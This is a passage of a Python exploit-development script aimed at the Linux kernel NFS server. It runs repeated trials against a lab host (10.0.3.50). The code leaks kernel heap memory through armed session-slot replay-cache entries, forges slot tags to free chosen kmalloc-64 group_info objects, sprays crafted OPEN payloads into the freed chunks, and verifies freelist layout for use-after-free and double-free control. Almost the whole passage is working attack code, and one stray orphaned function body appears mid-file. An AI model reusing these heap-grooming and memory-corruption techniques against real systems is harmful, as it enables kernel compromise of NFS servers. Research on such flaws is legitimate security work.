            disarm_writer(lab, s, w, t)
            return out
        st = RK.st_seq(lab.ch, s, src_i, forge_tag(dst_i, A, 64), 1)
        nowdst = slot_state(lab, dst["addr"])
        s.seq[dst_i] = nowdst["seqid"]        # the OOB copy rewrote it
        rp = leak_replay(lab, s, t)
        f = None
        if "err" not in rp:
            f = leak_fields(rp["blob"], rec_off(t["addr"], dst["addr"]))
        out["forge_A"] = dict(src=src_i, dst=dst_i, st=st,
                              leak=f, leak_ok=leak_ok(f, A, FUID | dst_i))
        d = disarm_writer(lab, s, w, t)
        out["disarm"] = dict(st=d["st"], succ_safe=d.get("succ_safe"))
        if "err" in rp or not out["forge_A"]["leak_ok"]:
            out["err"] = "forge A not leak-verified"
            return out
    # ---- free T, then S, through their owner slots
    sts = {}
    for kind, gi, own in (("T", T, oT), ("S", S, oS)):
        sts[kind] = two_op_store(lab, bs, own["i"], lab.ch.dirfh)
        if verbose:
            L("    owner store %s slot=%d %s" % (kind, own["i"], sts[kind]))
    out["owner_store"] = sts
    post = {k: lab.kc.read(v, CHUNK) for k, v in (("S", S), ("T", T))}
    out["usage_after"] = dict(S=gi_usage(lab, S), T=gi_usage(lab, T))
    for kind in ("S", "T"):
        gi = {"S": S, "T": T}[kind]
        cur = post[kind]
        out["freed_" + kind] = dict(
            changed=sum(1 for i in range(CHUNK) if pre[kind][i] != cur[i]),
            fp=cur[0x20:0x28].hex(), first=cur[0:8].hex())
    # ---- free A last, through the forged slot
    if do_a and out.get("forge_A", {}).get("leak_ok"):
        # is the just-freed T still free?  (nfsd allocates between requests)
        mid = {k: lab.kc.read(v, CHUNK) for k, v in (("S", S), ("T", T))}
        out["reuse_mid"] = {k: sum(1 for i in range(CHUNK)
                                   if mid[k][i] != pre[k][i]) for k in mid}
        st = two_op_store(lab, s, dst_i, lab.ch.dirfh)
        out["free_A_store"] = st
        curA = lab.kc.read(A, CHUNK)
        out["freed_A"] = dict(
            changed=sum(1 for i in range(CHUNK) if pre["A"][i] != curA[i]),
            fp=curA[0x20:0x28].hex(), first=curA[0:8].hex())
        # the forged slot must now hold the request cred, not A
        nowdst = slot_state(lab, dst["addr"])
        out["dst_after"] = dict(prin="%#x" % nowdst["prin"],
                                gi="%#x" % nowdst["gi"],
                                safe=cred_ok(lab, nowdst))
    # ---- LIFO + double-free check on the kmalloc-64 freelist
    try:
        rnd = RK.decode_free(lab, A, S)
        walk = fl_walk(lab, A, rnd, 8)
        out["freelist"] = dict(tail=["%#x" % x for x in walk],
                              head_is_A=True,
                              A_to_S=(len(walk) > 1 and walk[1] == S),
                              S_to_T=(len(walk) > 2 and walk[2] == T),
                              no_dup=(len(walk) == len(set(walk))))
    except (ValueError, IndexError):
        out["freelist"] = dict(err=True)
    if (out.get("freed_A") or {}).get("changed", 0) > 0:
        try:
            rnd = RK.decode_free(lab, A, S)
            walk = fl_walk(lab, A, rnd, 8)
            out["freelist"] = dict(tail=["%#x" % x for x in walk],
                                   A_to_S=(len(walk) > 1 and walk[1] == S),
                                   S_to_T=(len(walk) > 2 and walk[2] == T),
                                   no_dup=(len(walk) == len(set(walk))))
        except (ValueError, IndexError):
            out["freelist"] = dict(err=True)
    else:
        out["freelist"] = dict(err="A not freed")
    # ---- guest health
    try:
        st2, r_, _ = lab.ch.nf.call(F.compound(b"", [
            F.sequence(lab.ch.carrier, lab.ch.carrier_seq(), 0, 0),
            F.p32(F.OP_PUTROOTFH), F.p32(F.OP_GETFH)]), F.AUTH_UNIX)
        out["healthy"] = (F.walk(r_)[0] == 0)
    except (OSError, RuntimeError) as exc:
        out["healthy"] = "exc %r" % exc
    fl = out.get("freelist") or {}
    out["ok"] = bool(out["usage_after"]["S"] is not None
                     and (out["freed_S"]["changed"] > 0)
                     and (out["freed_T"]["changed"] > 0)
                     and (not do_a or out["freed_A"]["changed"] > 0)
                     and fl.get("A_to_S") and fl.get("S_to_T")
                     and fl.get("no_dup") and out.get("healthy") is True)
    out["rpc"] = lab.rpc - r0
    out["secs"] = round(time.time() - t0, 2)
    return out


def mode_v3(a):
    lab = RK.Lab(a)
    q3 = RK.Q3(lab, a)
    out = dict(trials=[], mode="v3", nslots=a.vslots)
    for i in range(a.n):
        try:
            r = v3_trial(lab, q3, nslots=a.vslots, verbose=bool(a.verbose),
                         do_a=bool(a.doa))
        except Exception as exc:                            # noqa: BLE001
            r = dict(err="EXC %r" % exc)
        r["i"] = i
        out["trials"].append(r)
        L("[v3 %02d] use=%s/%s own_st=%s freed=%s A_st=%s reuse=%s fl=%s "
          "healthy=%s err=%s %.1fs"
          % (i, r.get("usage_before", {}).get("S"),
             r.get("usage_after", {}).get("S"),
             {k: v.get("st") for k, v in (r.get("owner_store") or {}).items()},
             {k: (r.get("freed_" + k) or {}).get("changed") for k in "STA"},
             (r.get("free_A_store") or {}).get("st"), r.get("reuse_mid"),
             r.get("freelist"), r.get("healthy"), r.get("err"),
             r.get("secs", 0)))
        with open(a.json, "w") as fh:
            json.dump(out, fh, indent=1, default=_js)
    ok = sum(1 for t in out["trials"] if t.get("ok"))
    out["rate"] = dict(ok=ok, n=len(out["trials"]))
    L("[v3] %d/%d ok (%s)" % (ok, len(out["trials"]),
                              RK.pct(ok, len(out["trials"]))))
    with open(a.json, "w") as fh:
        json.dump(out, fh, indent=1, default=_js)
    return 0



# ---------------------------------------------------------------------- V2
NXT = 0x1D9                      # blob offset of the page after the armed slot


def arm_keep(lab, s, an):
    """Arm the 0xDE0 anchor of `s` and KEEP it armed; return the leak."""
    ch = lab.ch
    w, t = an["w"], an["t"]
    st1 = RK.st_seq(ch, s, w["i"], F.corrupt_tag(DATALEN), 1)
    st2 = RK.st_seq(ch, s, w["i"], F.short_tag(GROUP_INFO), 1)
    now = slot_state(lab, t["addr"])
    t.update(now)
    if not (RK.armed_ok(now) and now["status"] == REPLAY_CACHE):
        return dict(err="arm fields", st1=st1, st2=st2,
                    status="%#x" % now["status"])
    rp = leak_replay(lab, s, t)
    rp.update(st1=st1, st2=st2, an=an)
    return rp


def disarm_keep(lab, s, an):
    w, t = an["w"], an["t"]
    return disarm_writer(lab, s, w, t)


def gi_run_leak(blob, bases, nextoff, ngids=NG):
    """Runs of live 14-gid group_infos of ANY of our sessions in the page that
    follows the armed successor: chunk c sits at blob offset nextoff+c*0x40."""
    cmax = min(0x1000 // CHUNK, (DATALEN - nextoff) // CHUNK)
    ch = {}
    for c in range(cmax):
        o = nextoff + c * CHUNK
        g = W.gi_try(blob, o, bases, ngids)
        if g:
            ch[c] = g
    st, ln = RK.longest_run(ch, 0, cmax)
    return dict(start=st, n=ln, gis=sorted(ch),
                bases=sorted(set(g["base"] for g in ch.values())))


def watch_candidates(m):
    """Every slot t whose successor t+0x60 is also one of our slots, with the
    blob offset at which t's page ends (= where the next page starts).
    A later t exposes more of the next page: t at 0xDE0 -> 0x1D9, t at 0xF00
    -> 0xB9 (3911 of 4096 bytes visible)."""
    by = {x["addr"]: x for x in m}
    out = []
    for x in sorted(m, key=lambda y: y["addr"]):
        t = by.get(x["addr"] + SLOT)
        if not t:
            continue
        nextoff = 0x1000 - (t["off"] + 0x47)
        if nextoff < 0 or nextoff > DATALEN - 4 * CHUNK:
            continue
        out.append(dict(w=x, t=t, page=t["page"], nextoff=nextoff,
                        vis=DATALEN - nextoff, t_off="%#x" % t["off"]))
    out.sort(key=lambda d: -d["vis"])
    return out


def find_watch(lab, max_try=40, minrun=3, verbose=False, stats=None,
               max_arm=4):
    """A victim session with an armed slot t such that the LEAK of the page
    right above t's page shows >= minrun consecutive live 14-gid group_infos
    of one of our sessions (that page is the only kmalloc-64 page a replay can
    watch, so it must be the A/S/T page)."""
    tries = 0
    stats = stats if stats is not None else []
    bases = dict(lab.ch.gid_bases)
    for _k in range(max_try):
        try:
            s, sess, m = lab.victim()
        except RK.DRC as exc:
            return dict(err="DRC: %s" % exc, tries=tries, stats=stats,
                        bases=bases)
        cands = watch_candidates(m)[:max_arm]
        for an in cands:
            tries += 1
            rp = arm_keep(lab, s, an)
            if "err" in rp:
                disarm_keep(lab, s, an)
                continue
            run = gi_run_leak(rp["blob"], bases, an["nextoff"])
            try:
                kind = W.page_kind_of(lab.kc.read(an["page"] + 0x1000, 0x1000),
                                      bases)[0]
            except ValueError:
                kind = "?"
            stats.append(dict(t=tries, t_off=an["t_off"],
                              nextoff="%#x" % an["nextoff"],
                              leak_run=run["n"], start=run["start"],
                              n_gi=len(run["gis"]), kind=kind))
            if run["n"] >= minrun:
                return dict(s=s, sess=sess, m=m, an=an, blob=rp["blob"],
                            run=run, tries=tries, stats=stats, bases=bases)
            disarm_keep(lab, s, an)
            if verbose:
                L("    watch try %d t_off=%s: run=%d"
                  % (tries, an["t_off"], run["n"]))
    return dict(err="no watched page in %d arms" % tries, tries=tries,
                stats=stats, bases=bases)


def leak_verdict(blob, o, q3, bases):
    """Per-position verdict computed from the leak ALONE."""
    cur = blob[o:o + CHUNK]
    if len(cur) < CHUNK:
        return "off-window"
    for pay, kind in q3.payloads.items():
        if cur == pay:
            return "ours_ok:%s" % kind
    for pay, kind in q3.payloads.items():
        if cur[:0x20] == pay[:0x20] and cur[0x28:] == pay[0x28:]:
            return "ours_freed:%s" % kind
    if W.gi_try(cur, 0, bases, NG):
        return "ours_live"
    return "foreign"



    """Per-position verdict computed from the leak ALONE."""
    o = NXT + c * CHUNK
    cur = blob[o:o + CHUNK]
    for pay, kind in q3.payloads.items():
        if cur == pay:
            return "ours_ok:%s" % kind
    for pay, kind in q3.payloads.items():
        if cur[:0x20] == pay[:0x20] and cur[0x28:] == pay[0x28:]:
            return "ours_freed:%s" % kind
    if W.gi_try(cur, 0, {vgid0: "v"}, NG):
        return "ours_live"
    return "foreign"


def v2_trial(lab, q3, batch=8, maxopen=64, verbose=False, do_repair=True,
             max_try=40):
    """Split spray with a per-target leak verdict, re-leak every `batch`
    OPENs, repair only a position whose verdict is ours_live."""
    t0 = time.time()
    out = dict(batch=batch, maxopen=maxopen)
    r0 = lab.rpc
    w = find_watch(lab, max_try=max_try, minrun=3, verbose=verbose)
    out["watch"] = dict(tries=w.get("tries"), err=w.get("err"),
                        stats=(w.get("stats") or [])[-40:],
                        run=(w.get("run") or {}).get("n"),
                        start=(w.get("run") or {}).get("start"),
                        gid0=w["s"].gid0 if w.get("s") else None,
                        t_off="%#x" % w["an"]["t"]["off"] if w.get("an") else None)
    if "err" in w:
        return out
    vs, vm, blob = w["s"], w["m"], w["blob"]
    run, bases = w["run"], w["bases"]
    nextoff = w["an"]["nextoff"]
    page = w["an"]["page"] + 0x1000          # the page the replay watches
    coff = lambda c: nextoff + c * CHUNK      # page chunk c -> blob offset
    # three consecutive live group_infos of the watched page
    c0 = run["start"] + (run["n"] - 3) // 2
    A, S, T = (page + c0 * CHUNK, page + (c0 + 1) * CHUNK,
               page + (c0 + 2) * CHUNK)
    ctgt = dict(A=c0, S=c0 + 1, T=c0 + 2)
    out["triple"] = dict(A="%#x" % A, S="%#x" % S, T="%x" % T,
                         page="%x" % page, c=ctgt)
    out["verd0"] = {k: leak_verdict(blob, coff(c), q3, bases)
                    for k, c in ctgt.items()}
    # ---- P2: free A, land one conn on it
    f1 = q3.one_free(A, "V2F")
    out["free_A"] = dict(freed=f1.get("freed"), err=f1.get("err"))
    if not f1.get("freed"):
        disarm_keep(lab, vs, w["an"])
        out["err"] = "A not freed (%s)" % f1.get("err")
        return out
    h = RK.hunt_conn(lab, A, 90)
    out["hunt"] = dict(k=h.get("k"), sock=bool(h.get("sock")), err=h.get("err"))
    if not h.get("sock"):
        disarm_keep(lab, vs, w["an"])
        out["err"] = "no conn at A"
        return out
    for x in h.get("misses", []):
        RK.sock_close(x)
    q3.layouts = RK.build_layouts(q3, A, S, T)
    # ---- the 3-forge vehicle: free order T, S, A (descending address)
    v = RK.veh_new(lab, 42, uid0=q3.uidc)
    q3.uidc += 42
    vsess, vmm = RK.veh_slots(lab, v["s"])
    v.update(sess=vsess, m=vmm)
    vconn = (RK.sess_conns(lab.kc, vsess) or [None])[0]
    out["vehicle"] = dict(conn="%#x" % vconn if vconn else None,
                          conn_in_targets=bool(vconn in (A, S, T)))
    plan, why = RK.veh_forge(lab, v, [("T", T), ("S", S), ("A", A)], "F",
                             taglen=64, strict=True)
    if plan is None or not all(p["ok"] for p in plan):
        disarm_keep(lab, vs, w["an"])
        out["err"] = "forge failed (%s)" % why
        return out
    bad = RK.veh_safe(lab, v, plan)
    out["safe_bad"] = bad
    if bad:
        disarm_keep(lab, vs, w["an"])
        out["err"] = "unsafe vehicle %s" % bad[:3]
        return out
    preA, preS, preT = (lab.kc.read(x, CHUNK) for x in (A, S, T))
    st = lab.ch.destroy(v["s"].sid)
    time.sleep(0.03)
    out["destroy"] = st
    out["freed_by_forge"] = {k: lab.kc.read(a, CHUNK) != p for k, a, p in
                             (("A", A, preA), ("S", S, preS), ("T", T, preT))}
    # ---- split spray with the leak verdict
    st_after = leak_replay_idx(lab, vs, w["an"]["t"]["i"])
    blob = st_after.get("blob") if "err" not in st_after else blob
    verds = {k: leak_verdict(blob, coff(c), q3, bases) for k, c in ctgt.items()}
    out["verd_after_free"] = verds
    timeline, delay, sent, nonce = [], {}, 0, 0x200
    repairs = []
    for kind in ("A", "S", "T"):
        c = ctgt[kind]
        for _ in range(maxopen):
            if verds.get(kind) == "ours_ok:%s" % kind:
                break
            pay = RK.make_pay(q3, kind, nonce)
            nonce += 1
            try:
                lab.ch.open_name(pay, lab.ch.opensid, lab.ch.opensid)
            except (OSError, RuntimeError) as exc:
                out["err"] = "open: %r" % exc
                disarm_keep(lab, vs, w["an"])
                return out
            sent += 1
            if sent % batch == 0:
                rp = leak_replay_idx(lab, vs, w["an"]["t"]["i"])
                if "err" in rp:
                    out["err"] = "re-leak failed"
                    break
                blob = rp["blob"]
                verds = {k: leak_verdict(blob, coff(cc), q3, bases)
                         for k, cc in ctgt.items()}
                timeline.append((sent, dict(verds)))
                if kind not in delay and verds.get(kind) == "ours_ok:%s" % kind:
                    delay[kind] = sent
        if verds.get(kind) == "ours_ok:%s" % kind:
            delay.setdefault(kind, sent)
        elif verds.get(kind) == "ours_live" and do_repair:
            # the position still holds our live group_info: a legitimate
            # (single) kfree, then keep spraying
            rep = q3.one_free({"A": A, "S": S, "T": T}[kind], "V2R")
            repairs.append(dict(kind=kind, at=sent, err=rep.get("err"),
                                freed=rep.get("freed")))
            rp = leak_replay_idx(lab, vs, w["an"]["t"]["i"])
            if "err" not in rp:
                blob = rp["blob"]
                verds = {k: leak_verdict(blob, coff(cc), q3, bases)
                         for k, cc in ctgt.items()}
                out.setdefault("verd_after_repair", []).append(dict(verds))
                for _ in range(maxopen - (sent - 0)):
                    pay = RK.make_pay(q3, kind, nonce)
                    nonce += 1
                    lab.ch.open_name(pay, lab.ch.opensid, lab.ch.opensid)
                    sent += 1
                    if verds.get(kind) == "ours_ok:%s" % kind:
                        delay[kind] = sent
                        break
    out["timeline"] = timeline
    out["delay"] = delay
    out["sent"] = sent
    out["repairs"] = repairs
    out["verdict_final"] = verds
    # cross-check the leak verdict against kcore truth (same predicate family)
    kc = {}
    for kind, addr in (("A", A), ("S", S), ("T", T)):
        try:
            kc[kind] = RK.kind_at(q3, addr)
        except ValueError:
            kc[kind] = "?"
    out["final_kc"] = kc
    out["verd_vs_kc"] = sum(1 for k, v in verds.items()
                            if v == "ours_ok:%s" % k == "ours_ok:%s" % kc[k])
    out["landed"] = sorted(k for k in ("A", "S", "T")
                           if verds.get(k) == "ours_ok:%s" % k)
    out["all_three"] = len(out["landed"]) == 3
    # the vehicle's own conn must sit behind T and must not have taken a slot
    try:
        rnd = RK.decode_free(lab, A, S)
        walk = fl_walk(lab, A, rnd, 8)
        out["freelist"] = dict(tail=["%#x" % x for x in walk],
                               A_to_S=(len(walk) > 1 and walk[1] == S),
                               S_to_T=(len(walk) > 2 and walk[2] == T),
                               conn_behind_T=bool(vconn and vconn in walk[3:]),
                               no_dup=(len(walk) == len(set(walk))))
    except (ValueError, IndexError):
        out["freelist"] = dict(err=True)
    if vconn and (vconn & ~0xFFF) == page:
        o = coff((vconn - page) // CHUNK)
        out["vconn_in_leak"] = bool(W.conn_rec(blob, o))
    try:
        st2, r_, _ = lab.ch.nf.call(F.compound(b"", [
            F.sequence(lab.ch.carrier, lab.ch.carrier_seq(), 0, 0),
            F.p32(F.OP_PUTROOTFH), F.p32(F.OP_GETFH)]), F.AUTH_UNIX)
        out["healthy"] = (F.walk(r_)[0] == 0)
    except (OSError, RuntimeError) as exc:
        out["healthy"] = "exc %r" % exc
    # park the watch anchor: disarm + re-prime (never leave datalen=4096 up)
    try:
        out["disarm_watch"] = (disarm_keep(lab, vs, w["an"]) or {}).get("st")
    except Exception:                                   # noqa: BLE001
        out["disarm_watch"] = "EXC"
    out["rpc"] = lab.rpc - r0
    out["secs"] = round(time.time() - t0, 2)
    return out


def mode_v2(a):
    lab = RK.Lab(a)
    q3 = RK.Q3(lab, a)
    out = dict(trials=[], mode="v2", prespray=a.prespray)
    pre = []
    for _ in range(a.prespray):                 # groom: kmalloc-64 gi pages
        try:
            ps, _mr = lab.csess(42, ngids=NG)
            pre.append(ps.sid.hex())
        except RK.DRC as exc:
            L("[v2] prespray stopped: %s" % exc)
            break
    out["prespray"] = len(pre)
    L("[v2] prespray %d/%d" % (len(pre), a.prespray))
    for i in range(a.n):
        try:
            r = v2_trial(lab, q3, batch=a.batch, maxopen=a.maxopen,
                         verbose=bool(a.verbose), max_try=a.maxtry)
        except Exception as exc:                            # noqa: BLE001
            r = dict(err="EXC %r" % exc)
        r["i"] = i
        out["trials"].append(r)
        L("[v2 %02d] watch=%s triple=%s verd0=%s hunt=%s destroy=%s "
          "delay=%s sent=%s final=%s landed=%s repairs=%s healthy=%s err=%s "
          "%.1fs"
          % (i, r.get("watch"), r.get("triple"), r.get("verd0"),
             (r.get("hunt") or {}).get("k"), r.get("destroy"), r.get("delay"),
             r.get("sent"), r.get("verdict_final"), r.get("landed"),
             r.get("repairs"), r.get("healthy"), r.get("err"),
             r.get("secs", 0)))
        with open(a.json, "w") as fh:
            json.dump(out, fh, indent=1, default=_js)
    ok = sum(1 for t in out["trials"] if t.get("all_three"))
    out["rate"] = dict(ok=ok, n=len(out["trials"]))
    L("[v2] all-three %d/%d (%s)" % (ok, len(out["trials"]),
                                     RK.pct(ok, len(out["trials"]))))
    with open(a.json, "w") as fh:
        json.dump(out, fh, indent=1, default=_js)
    return 0


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=("probe", "v1", "v2", "v3"))
    ap.add_argument("--host", default="10.0.3.50")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--n", type=int, default=10)
    ap.add_argument("--vslots", type=int, default=12)
    ap.add_argument("--taglen", type=int, default=64)
    ap.add_argument("--verbose", type=int, default=0)
    ap.add_argument("--nodestroy", type=int, default=0)
    ap.add_argument("--discover", default="kcore", choices=("kcore", "leak"))
    ap.add_argument("--maxtry", type=int, default=40)
    ap.add_argument("--doa", type=int, default=1)
    ap.add_argument("--batch", type=int, default=8)
    ap.add_argument("--maxopen", type=int, default=64)
    ap.add_argument("--prespray", type=int, default=8)
    ap.add_argument("--json", default="experiments/zg_zero_oracle.json")
    a = ap.parse_args()
    return dict(probe=mode_probe, v1=mode_v1, v2=mode_v2,
                v3=mode_v3)[a.mode](a)


if __name__ == "__main__":
    sys.exit(main())
